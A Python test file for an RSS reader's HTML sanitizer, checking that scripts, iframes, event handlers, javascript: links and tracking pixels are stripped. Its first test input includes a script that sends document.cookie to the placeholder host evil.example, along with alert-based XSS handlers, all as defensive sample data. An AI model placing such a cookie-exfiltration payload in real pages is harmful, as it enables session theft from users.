"""Tests for nh3 HTML sanitization, tracking pixel stripping, and text extraction."""

from ulakrss.core.sanitizer import sanitize_and_extract, sanitize_html


def test_sanitize_strips_scripts_iframes_and_event_handlers() -> None:
    dirty = (
        '<p onclick="alert(1)">Hello <strong>world</strong></p>'
        "<script>fetch('https://evil.example/?c=' + document.cookie)</script>"
        '<iframe src="https://evil.example/embed"></iframe>'
        '<a href="javascript:alert(1)">bad</a>'
        '<a href="https://example.com/post">good</a>'
    )
    cleaned = sanitize_html(dirty)

    assert "<script" not in cleaned
    assert "<iframe" not in cleaned
    assert "onclick" not in cleaned
    assert "javascript:" not in cleaned
    assert "<strong>world</strong>" in cleaned
    assert 'href="https://example.com/post"' in cleaned
    assert 'rel="noopener noreferrer"' in cleaned


def test_sanitize_strips_tracking_pixels_but_keeps_real_images() -> None:
    dirty = (
        "<p>Article text</p>"
        '<img src="https://tracker.example/pixel.gif" width="1" height="1" alt="">'
        '<img src="https://tracker.example/zero.png" width="0" height="0">'
        '<img src="https://cdn.example/photo.jpg" width="800" height="600" alt="Photo">'
    )
    cleaned, plain = sanitize_and_extract(dirty)

    assert "tracker.example" not in cleaned
    assert "cdn.example/photo.jpg" in cleaned
    assert plain == "Article text"
